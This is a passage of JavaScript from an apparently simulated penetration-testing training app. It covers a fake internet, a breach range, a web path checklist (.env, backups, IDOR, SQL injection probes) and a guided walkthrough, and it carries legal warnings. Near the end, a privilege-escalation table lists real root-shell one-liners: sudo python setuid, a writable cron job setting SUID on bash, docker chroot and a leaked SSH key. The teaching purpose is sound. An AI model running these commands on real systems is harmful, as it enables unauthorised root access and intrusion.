      for (const item of mine) out.push('    ' + String(item.n).padStart(2) + '. ' + item.title + '  ·  ' + fmtBytes(item.bytes) + '  ·  ' + fmtWhen(item.at) + '  ·  ' + item.url);
      out.push('');
    }
    if (books.length) {
      out.push('  REFERENCE LIBRARIES that came with the app (' + books.length + ')');
      for (const item of books.slice(0, 30)) out.push('    ' + String(item.n).padStart(2) + '. ' + item.title + '  ·  ' + item.mb + ' MB  ·  ' + item.category +
        (typeof A !== 'undefined' && A.cyberFlags ? '  ·  ' + A.cyberFlags.libFlag(item) : ''));
      if (books.length > 30) out.push('    …and ' + (books.length - 30) + ' more');
      out.push('');
    }
    out.push('  BUILT-IN BROWSER SITES',
      '      Moundshroud Search   ·  https://search.moundshroud.example  (10.14.0.1 · indexes every fake site)', '',
      '  YOUR REPOSITORY STORE (not a target)',
      '      MoundHub             ·  https://moundhub.com  (your own commits — read it in the Browser, write it with git)', '');
    if (fake && fake.CW && fake.sites.length) {
      out.push('  THE FAKE INTERNET — generated sites from the Cyber Desktop (' + fake.sites.length + ' sites)');
      for (const site of fake.sites.slice(0, 12)) out.push('    ' + String(site.id).padStart(3) + '. ' + site.brand + '  ·  ' + site.host + '  (' + site.ip + ')  ·  ' + site.kind + trapTag(site));
      if (fake.sites.length > 12) out.push('      …and ' + (fake.sites.length - 12) + ' more — use `browser sites [query]` to search them all');
      out.push('');
    }
    const darks = fake && fake.CW && fake.CW.dark ? fake.CW.dark() : [];
    if (darks.length) {
      out.push('  THE FAKE DARK WEB — onion-only hidden services (' + darks.length + ' services · ' +
        darks.filter(s => s.market).length + ' markets, the rest sell nothing)');
      for (const site of darks) out.push('    ' + String(site.id).padStart(3) + '. ' + site.brand + '  ·  ' + site.host + '  (' + site.ip + ')  ·  ' + site.kind + (site.market ? ' · market' : ' · no sales'));
      out.push('      `browser dark [query]` lists them · `browser read|open <host>` works on every one · curl/wget/nmap/paths/breach too', '');
    }
    out.push('  browser read <n|host|url|current>    read any page or fake website (status, title, text)',
      '  browser source <n|host|url|current>  raw HTML/JSON/text source of any page or fake website',
      '  browser open <n|host|url|current>    open any site in the Browser (works on Cyber Desktop too)',
      '  browser sites [query]                list or search generated Cyber Desktop websites',
      '  browser virus                        how to scan a site yourself (no list of infected ones)',
      '  browser dark [query]                 the Fake Dark Web: every .onion hidden service in the onion section',
      '  browser tabs                         the pages the Browser has open right now',
      '  breach <n|host|web [n]|virus [n]>    simulated engagement against ANY browser website or library',
      '  curl · wget · nmap · whatweb · nikto · gobuster · sqlmap · dig · whois · ping · paths · tool · virus  all work on every website!');
    return out.join('\n');
  }

  function browserTabs() {
    const lib = typeof A !== 'undefined' && A.lib ? A.lib : null;
    if (!lib || !lib.tabs) return 'The Browser is not loaded yet — open it once, then try again.';
    let tabs = [], cur = null;
    try { tabs = lib.tabs() || []; } catch (e) { tabs = []; }
    try { cur = lib.current ? lib.current() : null; } catch (e) { cur = null; }
    if (!tabs.length) return 'The Browser has no page open right now.';
    return ['OPEN IN THE BROWSER — ' + tabs.length + ' tab' + (tabs.length === 1 ? '' : 's') +
      (cur && cur.url ? ' · showing: ' + (cur.title || '(no title)') + ' — ' + cur.url : ''), '']
      .concat(tabs.map((tab, i) => '  ' + String(i + 1).padStart(2) + '. ' + (tab.title || '(no title)') + (tab.url ? '  ·  ' + tab.url : '')))
      .join('\n');
  }

  /* the page as text, so reading a library here feels like curling a site rather than dumping HTML */
  function pageText(html) {
    return String(html)
      .replace(/<(script|style)[\s\S]*?<\/\1>/gi, ' ')
      .replace(/<!--[\s\S]*?-->/g, ' ')
      .replace(/<br\s*\/?>/gi, '\n')
      .replace(/<\/(p|div|h\d|li|tr|section|article|header|footer|nav|table|form|blockquote)>/gi, '\n')
      .replace(/<[^>]+>/g, '')
      .replace(/&nbsp;/g, ' ').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, '&')
      .replace(/[ \t]+\n/g, '\n').replace(/\n{3,}/g, '\n\n').trim();
  }
  function pageFacts(html) {
    const title = (/<title[^>]*>([\s\S]*?)<\/title>/i.exec(html) || [])[1] || '';
    const count = tag => (String(html).match(new RegExp('<' + tag + '\\b', 'gi')) || []).length;
    return {
      title: pageText(title).replace(/\s+/g, ' ').trim(),
      h1: count('h1'), h2: count('h2'), links: count('a'), forms: count('form'), inputs: count('input'), scripts: count('script')
    };
  }

  async function readPage(item, source) {
    if (item.kind === 'fake' || item.kind === 'hub') return fakeRead(item, source);
    if (!item.url) {
      return '“' + item.title + '” is one of the bundled reference libraries (' + item.mb + ' MB), not a page file:\n' +
        '  browser open ' + item.n + '   opens it in the Browser\n' +
        '  breach ' + item.n + '        makes it the target of the simulated engagement';
    }
    let status = 0, html = '';
    try {
      const r = await fetch(item.url, { cache: 'no-store' });
      status = r.status;
      html = await r.text();
    } catch (e) {
      return 'browser: could not read ' + item.url + ' — ' + String(e && e.message || e);
    }
    const facts = pageFacts(html);
    const head = ['HTTP ' + status + ' · text/html · ' + fmtBytes(html.length) + ' · ' + item.url,
      'Library: ' + libLine(libOfUrl('/wiki/random?content=' + encodeURIComponent(item.id))),
      'Title: ' + (facts.title || '(none)'),
      'Page: ' + facts.h1 + ' h1 · ' + facts.h2 + ' h2 · ' + facts.links + ' links · ' + facts.forms + ' form' + (facts.forms === 1 ? '' : 's') +
      ' · ' + facts.inputs + ' inputs · ' + facts.scripts + ' script' + (facts.scripts === 1 ? '' : 's'), ''].join('\n');
    if (source) return head + html.slice(0, 6000) + (html.length > 6000 ? '\n… ' + fmtBytes(html.length - 6000) + ' more (browser read gives the text)' : '');
    const text = pageText(html);
    const lines = text.split('\n');
    return head + (lines.length > 80 ? lines.slice(0, 80).join('\n') + '\n… ' + (lines.length - 80) + ' more lines' : text);
  }

  async function openInBrowser(item) {
    const lib = typeof A !== 'undefined' && A.lib ? A.lib : null;
    if (!lib || !lib.openUrl) return 'The Browser is not loaded yet — try again in a moment.';
    try { if (lib.init) await lib.init(); } catch (e) { }
    const inCyber = typeof A !== 'undefined' && A.cur === 'cyber' && A.cyberDesktop && A.cyberDesktop.api && A.cyberDesktop.api.openSite;
    if ((item.kind === 'hub' || (item.site && item.site.hub))) {
      if (inCyber) A.cyberDesktop.api.openSite('https://' + HUB_HOST);
      else if (lib.hub) lib.hub();
      else lib.openUrl('https://' + HUB_HOST, 'MoundHub');
      return 'Opened MoundHub (https://moundhub.com) in the Browser.';
    }
    if (item.kind === 'fake' && item.site) {
      const url = 'https://' + item.site.host + (item.path || '/');
      if (inCyber) A.cyberDesktop.api.openSite(url);
      else if (lib.openSite) lib.openSite(url, item.title);
      else lib.openUrl(url, item.title);
      return 'Opened “' + item.title + '” (' + url + ') in the Browser. It is a generated site from the fake internet.';
    }
    if (item.url) lib.openUrl(item.url, item.title);
    else lib.openUrl('/wiki/random?content=' + encodeURIComponent(item.id), item.title);
    return 'Opened “' + item.title + '” in the Browser tab.';
  }

  function browserSiteList(fake, query, onlyVirus, onlyDark) {
    if (!fake || !fake.CW) return 'The fake internet is still loading — try again in a moment.';
    const q = String(query || '').trim();
    const darks = fake.CW.dark ? fake.CW.dark() : [];
    let list = q ? (onlyDark ? darks.filter(s => (s.brand + ' ' + s.host + ' ' + s.kind + ' ' + (s.tagline || '')).toLowerCase().includes(q.toLowerCase())) : fake.CW.search(q, 80)) : (onlyDark ? darks : fake.sites);
    if (onlyVirus) return TRAP_SCAN_HINT;
    const total = onlyDark ? darks.length : fake.sites.length;
    const head = (onlyDark ? 'FAKE DARK WEB — onion-only hidden services' : 'CYBER DESKTOP FAKE INTERNET') +
      (q ? ' matching “' + q + '”' : '') + ' · ' + list.length + ' shown of ' + total + ' total';
    if (!list.length) return head + '\n  No sites matched. Type any made-up domain (e.g. `browser open mysite.shop`) and it will be created.';
    return [head, ''].concat(
      list.slice(0, 40).map(s => '  ' + String(s.id).padStart(3) + '. ' + s.host.padEnd(28) + ' ' + s.ip.padEnd(13) + ' ' + s.brand + ' (' + s.kind + ')'),
      list.length > 40 ? ['', '  …and ' + (list.length - 40) + ' more. Narrow with a keyword: `browser ' + (onlyVirus ? 'virus' : 'sites') + ' <word>`.'] : [],
      ['', '  Every site works with: browser read|source|open|breach <host> · curl · wget · nmap · whatweb · nikto · gobuster · sqlmap · dig · whois · paths · tool · virus scan'],
      ['', '  Every site LEAKS its users at /dump/users.csv (names, e-mails, session IPs, passwords): `leaked <host>` prints it,'],
      ['', '  `nmap <ip>` finds that user\'s PC and `ssh user@<ip>` (with the password from the dump) opens it: ls, cat, grep, exit.']
    ).join('\n');
  }

  async function browserCommand(rest) {
    const w = argvOf(rest);
    const sub = (w[0] || 'list').toLowerCase();
    const tail = w.slice(1).join(' ').trim();
    const items = await browserItems();
    const fake = fakeWorld();
    if (sub === 'list' || sub === 'ls' || sub === 'all') return browserList(items, fake);
    if (sub === 'tabs' || sub === 'windows') return browserTabs();
    if (sub === 'sites' || sub === 'web' || sub === 'fake' || sub === 'search') return browserSiteList(fake, tail, false);
    if (sub === 'virus' || sub === 'trapped' || sub === 'malware') return browserSiteList(fake, tail, true);
    if (sub === 'dark' || sub === 'darkweb' || sub === 'onion' || sub === 'onions') return browserSiteList(fake, tail, false, true);
    /* every website in the Cyber Desktop browser (generated sites, trapped fake-virus sites, custom domains,
       search.moundshroud.example, moundhub.com, current tab, imported pages, reference libraries) answers here */
    if (['read', 'cat', 'source', 'src', 'open', 'go', 'breach', 'pentest'].includes(sub)) {
      const targetArg = tail || (/^(?:read|cat|source|src)$/.test(sub) ? 'current' : '');
      if (sub === 'breach' || sub === 'pentest') {
        if (!inBreachSandbox()) return breachMovedMsg('browser ' + sub);
        return await startBreach(targetArg);
      }
      const item = browserPick(items, targetArg);
      if (item) {
        if (sub === 'read' || sub === 'cat') return await readPage(item, false);
        if (sub === 'source' || sub === 'src') return await readPage(item, true);
        return await openInBrowser(item);
      }
      const at = fakePick(fake.CW, targetArg, { create: true });
      if (at && at.site) {
        const site = { kind: at.hub ? 'hub' : 'fake', hub: !!at.hub, id: at.site.host, title: at.site.brand, site: at.site, path: at.path, n: 'web' };
        if (sub === 'read' || sub === 'cat') return fakeRead(site, false);
        if (sub === 'source' || sub === 'src') return fakeRead(site, true);
        return await openInBrowser(site);
      }
      return (targetArg ? 'browser ' + sub + ': nothing matches “' + targetArg + '”.\n' : 'browser ' + sub + ': name a page number, slug, host, URL, `web <n>`, `virus <n>`, or `current`.\n') +
        'Type `browser` to list libraries and sites; `virus scan <host>` checks one site for a trap.';
    }
    return 'usage: browser [list|tabs|sites [q]|virus [q]] · browser read|source|open|breach <n|slug|host|url|web [n]|virus [n]|current>\nType browser for the list.';
  }

  /* ---- `paths`: the checklist a tester runs on a website ------------------------------------------------------- */
  /* None of these names are secrets: they are the ordinary things a web server answers for, in the order a tester
     checks them. On the Cyber Desktop's fake internet each one found pays the practice bank once. Everything is
     simulated inside this page, and nothing is requested from anywhere. */
  const PATHS = [
    ['/robots.txt', 'the pages the owner told search engines to skip: the Disallow lines name the hidden folders', 8],
    ['/.env', 'a config file left in the web root: usually the DB password, often the admin path or staff credentials too', 45],
    ['/login', 'sign in with the staff email and password the .env printed (or SQLi bypass)', 60],
    ['/<staff path>', 'the random folder robots.txt named. 403 means it is there but needs the sign-in', 20],
    ['/<staff path>/content', 'staff home-page editor (available once signed in)', 0],
    ['/<staff path>/backup.zip', 'inside the staff area: an old copy with the JWT secret and the credentials again', 90],
    ['/api/users', 'a JSON list of every account and its API key', 25],
    ['/api/orders/<id>', 'an order that is not yours: the ownership check is missing (IDOR)', 35],
    ['/api/search?q=\'', 'a quote in the search box — a SQL error means the query is glued together', 40],
    ['/sitemap.xml', 'the pages the site wants found; the interesting half is the ones it does not', 0],
    ['/admin', 'the usual name for the staff area. /staff, /backoffice and /ops are worth trying too', 0],
    ['/uploads', 'uploaded files, sometimes listed and sometimes executable', 0]
  ];
  function pathsCommand(rest) {
    const want = String(rest == null ? '' : rest).trim();
    const { CW } = fakeWorld();
    let host = '', brand = '', targetSite = null;
    if (want) {
      const at = fakePick(CW, want, { create: true });
      if (!at || !at.site) return 'paths: “' + want + '” is not a recognised website.\nName any host from the Cyber Desktop browser, `paths web`, `paths virus`, or `paths current`. MoundHub is not a target.';
      if (isChurchSite(at.site)) return sanctuary('paths', at.site);
      targetSite = at.site; host = targetSite.host; brand = targetSite.brand;
    }
    const out = [host ? 'PATHS TO TRY · ' + brand + ' · ' + host + (targetSite && targetSite.ip ? ' (' + targetSite.ip + ')' : '') + trapTag(targetSite) : 'PATHS TO TRY · the checklist, for any site'];
    out.push('  Nothing here is a secret. These are the ordinary things a web server answers for, in the order a');
    out.push('  tester checks them. ' + (host ? 'Open them in the Cyber Desktop browser, or read them from here with curl.' : 'Give  paths <host>  and the list comes back as addresses you can type.'));
    out.push('');
    if (targetSite && targetSite.hub) {
      return 'paths: MoundHub is your own repository store, not a target.\n' +
        '  Its pages show the commits you made here: open https://moundhub.com in the Browser to read them, and use git from this shell to write them.\n' +
        '  There is nothing on it to scan, so no path list is offered. Name a fake-internet host instead.';
    } else if (targetSite && targetSite.portal) {
      [['/', 'Moundshroud Search portal home'], ['/?q=bank', 'search every generated site'], ['/robots.txt', 'crawler rules']].forEach(([p, why]) => {
        out.push('  https://' + host + p, '      ' + why);
      });
    } else if (targetSite && /^ghostleaks\.onion$/i.test(host) && typeof A !== 'undefined' && A.cyberLeaks) {
      /* the leak site is an archive: every batch and every published file in it has its own address */
      const LK = A.cyberLeaks, batch = LK.archive[0];
      out.push('  WHAT THE LEAK SITE PUBLISHES (' + LK.count() + ' batches · ' + LK.files() + ' files)');
      LK.paths().forEach(p => out.push('  https://' + host + p));
      out.push('  https://' + host + '/raw/<batch>/<file>', '      every file a batch lists: curl it, or wget it and read it back');
      if (batch) batch.docs.slice(0, 6).forEach(d => out.push('      https://' + host + '/raw/' + batch.slug + '/' + d.path));
      out.push('');
    } else if (targetSite && targetSite.dark && CW.dirScan) {
      /* a hidden service answers only its own routes: a scan lists those, and nothing is invented */
      const found = CW.dirScan(targetSite);
      out.push('  WHAT THIS HIDDEN SERVICE ANSWERS (' + found.length + ' paths)' );
      found.forEach(f => {
        out.push('  https://' + host + f.path);
        out.push('      ' + f.status + ' · ' + String(f.size) + ' bytes' + (f.note ? ' · ' + f.note : ''));
      });
      out.push('');
    } else {
      const orderId = targetSite && targetSite.orders && targetSite.orders[0] ? targetSite.orders[0].id : '<id>';
      if (targetSite && targetSite.cat && targetSite.cat.route) {
        out.push('  https://' + host + targetSite.cat.route, '      the site\'s main ' + targetSite.cat.routeLabel + ' section');
      }
      const leakPaths = (targetSite && targetSite.sec && targetSite.sec.leaks) ? targetSite.sec.leaks.map(f => f.path) : [];
      if (targetSite && targetSite.sec) {
        const sec = targetSite.sec, tier = sec.difficulty;
        out.push('  HOW EXPOSED IS THIS ONE?   ' + tier);
        if (tier === 'extremely-easy' || tier === 'easy') {
          leakPaths.forEach(p => out.push('  https://' + host + p));
          out.push('      the configuration files this site left in the web root: directory scanning and guessing both find them');
        } else if (tier === 'medium') {
          out.push('  https://' + host + (sec.secretPath || leakPaths[0]));
          out.push('      a scan finds this one; the rest is spread over ' + Math.max(1, leakPaths.length - 1) + ' other file(s) you have to guess');
        } else {
          out.push('  none by name — a wordlist mostly returns 404s on a site run this carefully');
          out.push('      the trail starts at https://' + host + (sec.cluePath || '/robots.txt') +
            (sec.hopPath ? ', which points at ' + sec.hopPath : '') + ': read it, follow what it names');
        }
        out.push('');
      }
      PATHS.forEach(([p, why, money]) => {
        const easyish = targetSite && targetSite.sec && /easy/.test(targetSite.sec.difficulty);
        const shown = p === '/.env' && easyish && leakPaths.length ? leakPaths[0] : p.replace('<id>', String(orderId));
        out.push('  ' + (host ? 'https://' + host + shown : p));
        out.push('      ' + why + (host && money ? '   ·   pays $' + money : ''));
      });
    }
    out.push('');
    out.push('  HOW TO READ THE ANSWER');
    out.push('    200 the page is there · 403 it exists and needs the sign-in first · 404 that name is not on this site');
    out.push('');
    if (!host) {
      out.push('  paths <host|url>    the same checklist as addresses for one site, e.g.  paths amberbasket.shop');
      out.push('  paths web           pick a random site from the Cyber Desktop\'s fake internet');
      out.push('  paths virus         the same checklist for a site picked at random');
      out.push('  paths current       checklist for the website currently open in the Browser');
      out.push('  targets             every site and page a breach can be pointed at');
    } else {
                if (targetSite && A.cyberPcs) {
            const users = A.cyberPcs.roster(targetSite);
            if (users.length) {
              out.push('  https://' + host + '/dump/users.csv', '      the user table a backup script left in the web root: ' + users.length + ' accounts, their IPs and their passwords');
              out.push('      nmap ' + users[0].ip + '   ·   ssh ' + users[0].handle + '@' + users[0].ip + '   (password in the dump)');
              out.push('');
            }
          }
          out.push('  next  breach ' + host + '   runs the full simulated engagement against this site');
      out.push('  try   curl -s https://' + host + '/robots.txt   ·   gobuster dir -u https://' + host);
      out.push('  note  every site hides it differently: the staff folder shows up in robots.txt, a leaked config, a JS bundle');
      out.push('        or a clue chain, depending on how well the site is run. Gobuster lists what is discoverable by name.');
    }
    out.push('  All of it is simulated inside this page; no request leaves the computer.');
    return out.join('\n');
  }

  /* ---- the breach range: a simulated engagement against your own offline pages -------------------------------- */
  /* Every page the Browser holds becomes a target in the Pentest range the playground already ships, mounted here in
     the mound shell. An imported page's own source is the target's front page — the thing being broken into is your
     material — while every host, user, secret, endpoint and shell behind it is invented and lives inside this page.
     No socket is opened, no site or PC is contacted, and the library file is never changed. */
  let breach = null, breachItem = null;
  /* a remote session on a leaked user PC: pcSession owns every line until exit, pcAuth is the password prompt */
  let pcSession = null, pcAuth = null;
  /* An open range is still the moundshell. Its prompt is the session’s real identity (kali@pentest only when the
     Cyber VM signed this shell in), and every command the range does not program is handed to the app’s own bash,
     so ls, cat, echo, python, git and the rest never become “command not found” just because a range is open. */
  const rangeOptions = () => ({
    prompt: () => shellIdentity() + ':~$ ',
    /* a range download is written into this shell's own files, so the next ls, cat, unzip or python run
       sees the same bytes the range reported (same writer the moundshell's wget and curl -o use) */
    saveFile: (name, body) => {
      const rel = normRel(name);
      if (!rel || !room || !room.applyFiles) return rel || String(name || '');
      room.applyFiles({ [PREFIX + rel]: String(body == null ? '' : body) }, []);
      return rel;
    },
    fallback: line => {
      if (!room) return 'bash: the shell is still loading — try again in a moment.';
      try {
        const git = gitCommand(line);
        if (git !== null) return git;
        const before = snapshot;
        const text = room.run(line);
        snapshot = flat(room.snapshot().tree);
        try { persist(before, snapshot); } catch (e) { }
        return text;
      } catch (e) { return 'bash: ' + String(e && e.message || e); }
    }
  });

  /* ---- `solve`: a FLAG from any fake website, Browser library or Open Range PC pays the practice bank -------- */
  async function solveCommand(rest) {
    const F = (typeof A !== 'undefined' && A.cyberFlags) || null;
    if (!F) return 'solve: the Cyber Desktop is still loading — try again in a moment.';
    const text = String(rest == null ? '' : rest).trim();
    if (!text || /^(?:list|board|progress|help|\?)$/i.test(text)) return await F.board();
    let res;
    try { res = await F.submit(text); } catch (e) { return 'solve: ' + String(e && e.message || e); }
    const money = n => '$' + Number(n || 0).toFixed(2);
    if (res.status === 'paid') return '✓ FLAG accepted · ' + res.label + '\n' +
      '  +' + money(res.amount) + ' paid into the Cyber Desktop practice bank · balance ' + money(res.balance) + '\n' +
      '  Spend it in Cyber Desktop › Bank › Cosmetics shop.';
    if (res.status === 'known') return '✓ That flag was already submitted — each flag pays once. Balance ' + money(res.balance) + '.';
    if (res.status === 'malformed') return 'solve: a flag looks like FLAG{...} — paste the whole thing, braces included.\n' +
      'Type `solve` on its own to see where the flags are and how many you have submitted.';
    if (res.status === 'unavailable') return 'solve: the practice bank is not loaded yet — try again in a moment.';
    return 'solve: that flag is not on the Cyber Desktop\'s fake internet, its libraries or the Open Range.\n' +
      'Type `solve` on its own to see where the flags are.';
  }

  /* ---- `range`: the Open Range website's endless PCs, listed the way moundshell lists anything else ------------- */
  function rangeCommand(rest) {
    const { CW } = fakeWorld();
    const R = CW && CW.range;
    if (!R) return 'range: the Cyber Desktop is still loading — try again in a moment.';
    const want = String(rest == null ? '' : rest).trim();
    const ns = /^(\d+)$/.exec(want);
    const page = ns ? Math.max(1, +ns[1]) : 1;
    const machines = R.list(page, 14);
    const out = ['MOUNDSHROUD OPEN RANGE · ' + R.host + ' · page ' + page + ' of ∞ invented PCs', ''];
    out.push('  #     machine                             address          os · role                                tier');
    machines.forEach(m => out.push('  ' + String(m.n).padStart(4, '0') + '  ' + m.host.padEnd(34) + ' ' + m.ip.padEnd(16) + ' ' +
      (m.os + ' · ' + m.role).padEnd(39) + ' ' + m.tier));
    out.push('');
    out.push('  breach ' + machines[0].ip + '        start a simulated engagement against that PC');
    out.push('  breach ' + machines[0].host);
    out.push('  range ' + (page + 1) + '                 next page · range 1 is the first');
    out.push('  Open ' + R.pageUrl(page) + ' in the Browser for the full index and each PC\'s details.');
    out.push('  Owning a PC pays the practice bank; its FLAG (on the staff page) can be sent with `solve FLAG{...}`.');
    out.push('  Everything is invented in this page: no machine is contacted and no socket is opened.');
    return out.join('\n');
  }

  /* `breach <target>` prints this once, so an engagement never starts with the learner guessing which commands the
     range answers to: every one of them, in the order an engagement uses them. */
  const BREACH_MANUAL = [
    'BREACH COMMANDS — everything the range answers to',
    '  status · objectives   the checklist: every step still open, with the exact command for this target',
    '  hint                  only the next command, nothing else',
    '  targets               every host and address in scope here',
    '  libraries · target <n|slug>   your own offline libraries · switch this engagement to one',
    '  exploit               the whole chain, step by step',
    '  map · depth           the campaign ladder · the floor you are on and how far it goes',
    '  loot · report         secrets collected so far · findings with severity, evidence and the fix',
    '  guide · guide next    the guided walkthrough · its next move on this target',
    '  note <text>           keep a note with the engagement (loot shows it)',
    '  next · reset-target   close a finished floor · rebuild this floor with fresh secrets',
    '  shell                 work on the box once a webshell is uploaded (exit drops back out)',
    '  nmap · whatweb · gobuster · nikto · curl · sqlmap · strings · unzip   the tools that do the work',
    '  breach help · breach end   every breach form · leave the range and go back to the mound shell'
  ].join('\n');

  async function startBreach(want) {
    const TP = window.TerminalPlayground;
    if (!TP || !TP.makePentest || !TP.setPentestLibraries) return 'The range engine is still loading — try again in a moment.';
    const { CW } = fakeWorld();
    let asked = String(want == null ? '' : want).trim();
    /* `breach current` targets whatever website is open in the Cyber Desktop browser */
    if (/^(?:current|@current|active|here)$/i.test(asked)) asked = currentBrowserUrl() || 'web';
    /* the real OWASP Juice Shop is the one target that is an actual program: `breach juice` hands it to the shop */
    if (/^(?:juice|juice-shop|juice-sh\.op|juice-shop\.local)$/i.test(asked)) return await juiceBreach();
    /* check if `asked` refers to ANY Cyber Desktop browser website: fake site, trapped fake-virus site, custom domain,
       simulated IP, search.moundshroud.example, or moundhub.com */
    const explicitWeb = /^(?:web|virus|trapped|malware|portal|search)\b/i.test(asked) || isHubTarget(asked) ||
      /^https?:\/\//i.test(asked) || /^\d{1,3}(?:\.\d{1,3}){3}(?:\/|$)/.test(asked) || /\.[a-z]{2,12}(?::\d+)?(?:\/|$)/i.test(asked);
    const items = await browserItems();
    const libItem = !explicitWeb && asked ? browserPick(items, asked) : null;
    if (!libItem && asked) {
      let at = fakePick(CW, asked, { create: true });
      if (at && at.site && isChurchSite(at.site)) {
        if (/^(?:web|virus|trapped|malware|portal)$/i.test(asked)) {
          const C = churchApi();
          const alt = C ? C.elsewhere(at.site, /^(?:virus|trapped|malware)$/i.test(asked)) : null;
          if (alt) at = { site: alt, path: '/' };
        } else {
          return sanctuary('breach', at.site);
        }
      }
      if (at && at.site) {
        const fake = at.site;
        const html = at.hub ? serveHub('/').body : CW.homeHtml(fake);
        /* an Open Range PC keeps the address the range index gave it, so nmap/curl here match the website */
        const targetIp = (fake.range && fake.range.ip) || fake.ip;
        TP.setPentestLibraries([{ title: fake.brand + ' · ' + fake.host, name: fake.host, host: fake.host, ip: targetIp, html, cyberSite: at.hub ? null : fake }]);
        breach = TP.makePentest(rangeOptions());
        breachItem = { title: fake.brand + ' (' + fake.host + ')', host: fake.host, site: fake };
        const opened = breach.run('target 1');
        /* asked after the target is chosen: the site's own tier decides whether 🎯 Target help exists here */
        syncTargetHelp();
        return 'BREACH RANGE · ' + fake.brand + ' · ' + fake.host + ' (' + (targetIp || '10.10.10.5') + ')\n' +
          (at.hub ? '  simulated engagement targeting a local mirror of MoundHub\n'
            : '  a generated site from the Cyber Desktop\'s fake internet: its front page, accounts, .env, APIs and backend are mapped here\n') +
          '\n' + opened + '\n\n' +
          'Every host, account, key, endpoint and fake box behind this site is invented in memory — no socket is opened and\n' +
          'nothing is contacted. Its staff area is reachable, and the deploy secret is waiting behind it.\n\n' +
          BREACH_MANUAL + '\n\n' +
          targetHelpLine();
      }
      if (explicitWeb) {
        return 'breach: “' + asked + '” could not be resolved.\nTry `breach web`, `breach virus`, `breach <host>`, or `targets`.';
      }
    }
    if (!items.length) {
      /* no imported/reference libraries: target the currently open browser site or a fake site so `breach` always works */
      if (CW) return await startBreach(currentBrowserUrl() || 'web');
      return 'The Browser holds no libraries yet. Import one there first (📥 Import takes a page\'s source), then run breach again.';
    }
    const own = items.find(item => item.kind === 'mine');
    const cur = !asked ? currentBrowserUrl() : '';
    if (!asked && cur && fakePick(CW, cur, { create: false })) return await startBreach(cur);
    const key = asked || String((own || items[0]).n);
    const item = libItem || browserPick(items, key);
    if (!item) return 'No page or website matches “' + key + '”. Type `browser` or `targets` to list them.';
    let html = '';
    if (item.url) {
      try { const r = await fetch(item.url, { cache: 'no-store' }); if (r.ok) html = await r.text(); } catch (e) { html = ''; }
    }
    const libraries = items.map(it => ({ title: it.title, name: it.id, html: it.n === item.n ? html : '' }));
    TP.setPentestLibraries(libraries);
    breach = TP.makePentest(rangeOptions());
    breachItem = item;
    const opened = breach.run('target ' + item.n);
    syncTargetHelp();
    return 'BREACH RANGE · ' + item.title + '\n' +
      (html ? '  front page: the page you imported, read from this app (' + fmtBytes(html.length) + ')\n' : '  front page: invented, because a bundled reference library has no single page file\n') +
      '\n' + opened + '\n\n' +
      'A simulation on your own offline copy: every host, user, password, endpoint and fake box behind the page is\n' +
      'invented and lives inside this page — no socket is opened, no site or network is contacted, and the library\n' +
      'file is never changed.\n\n' +
      BREACH_MANUAL + '\n\n' +
      targetHelpLine().replace(/\.$/, '') + ' · browser lists the libraries again.';
  }

  async function breachCommand(arg) {
    const words = String(arg == null ? '' : arg).trim();
    if (/^(end|off|stop|leave|quit|exit)$/i.test(words)) {
      const title = breachItem ? breachItem.title : 'the range';
      breach = null; breachItem = null;
      syncTargetHelp();
      return 'Left the breach range (' + title + '). Back in the mound shell: ls, cat, git … · browser lists the libraries.';
    }
    if (/^(help|\?)$/i.test(words)) {
      return ['breach [n|slug|host|url]  start a simulated engagement against ANY browser website or library',
        'breach web [n]            a site from the Cyber Desktop\'s fake internet (random if no number)',
        'breach virus [n]          a site picked at random from the Cyber Desktop browser',
        'breach current            the website currently open in the Cyber Desktop browser',
        'breach juice              the real OWASP Juice Shop on this PC (starts it, opens the Browser tab)',
        'breach end                leave the range and return to the mound shell',
        '',
        'Inside the range: nmap · whatweb · gobuster · nikto · curl · sqlmap · shell · sudo -l · loot · hint · targets · help (opens the help window)',
        'Easy and medium targets also get 🎯 Target help in the toolbar (Help → 🎯 This target): every command explained for THIS target.',
        'Hard and extreme targets switch that page off on purpose — use status, hint, loot and guide instead.',
        'Everything is invented and runs inside this page; nothing is sent anywhere.'].join('\n');
    }
    return await startBreach(words);
  }

  /* ---- the walkthrough: an extremely detailed guided engagement --------------------------------------------- */
  /* `guide` turns a walkthrough on: a step-by-step engagement against one of your own offline pages, in the breach
     range. It reads the live range (which objectives it has ticked, the target's host and IP, the hidden staff path,
     the privesc in play) so every command it prints is the exact command that works here, and `guide next` only moves
     on once the range has really ticked the objective the step teaches. Everything below is educational: the target
     is a page the user imported, the server and box are invented in memory, and nothing leaves this page. */
  let walk = { on: false, step: 0 };

  const WALK_LAW = [
    'THE RULES — read these once, they are the actual lesson',
    '  · The target is a page YOU imported into the Browser. It is your file on your PC.',
    '  · Nothing leaves this page. The host, its users, passwords, files, flags and the box behind it are invented in',
    '    memory: no socket, no DNS lookup, no packet. The library file is read once and never written.',
    '  · Pointing these techniques at anything you do not own or have written permission to test is a crime in most',
    '    countries (Computer Misuse Act, CFAA and equivalents). Being able to do it is not permission to do it.',
    '  · A real engagement has a signed scope, a time window, an emergency contact, and one rule above all: stop at the',
    '    first real proof, write it down, and report it instead of going further.'
  ].join('\n');

  const WALK_PRIVESC = {
    'sudo-python': {
      tell: 'sudo -l shows (ALL) NOPASSWD: /usr/bin/python3 — a whole interpreter, for anyone, without a password.',
      run: 'sudo /usr/bin/python3 -c "import os; os.setuid(0); os.system(\'/bin/sh\')"'
    },
    'suid-find': {
      tell: 'sudo -l shows /usr/bin/apt-get without a password, and apt-get runs maintainer scripts as root.',
      run: 'sudo apt-get update'
    },
    'writable-cron': {
      tell: 'crontab -l shows /opt/backup.sh run by root every minute — and the file is world-writable.',
      run: 'echo "chmod +s /bin/bash" > /opt/backup.sh   then   wait'
    },
    'docker-group': {
      tell: 'id shows the account is in the docker group, and docker group membership is host root by design.',
      run: 'docker run -v /:/mnt alpine chroot /mnt /bin/sh'
    },
    'ssh-key': {
      tell: 'the maint user left a private SSH key in /home/maint/.ssh/id_rsa, and root accepts it.',
      run: 'ssh -i /home/maint/.ssh/id_rsa root@localhost'
    }
  };

  function walkInfo() {
    const s = breach && breach.snapshot ? breach.snapshot() : null;
    const host = (s && s.host) || 'the target';
    return {
      s, host, base: 'http://' + host, ip: (s && s.ip) || '', depth: (s && s.depth) || 1,
      adminPath: (s && s.adminPath) || '/staff', privesc: (s && s.privesc) || 'sudo-python',
      sec: (s && s.sec) || null,
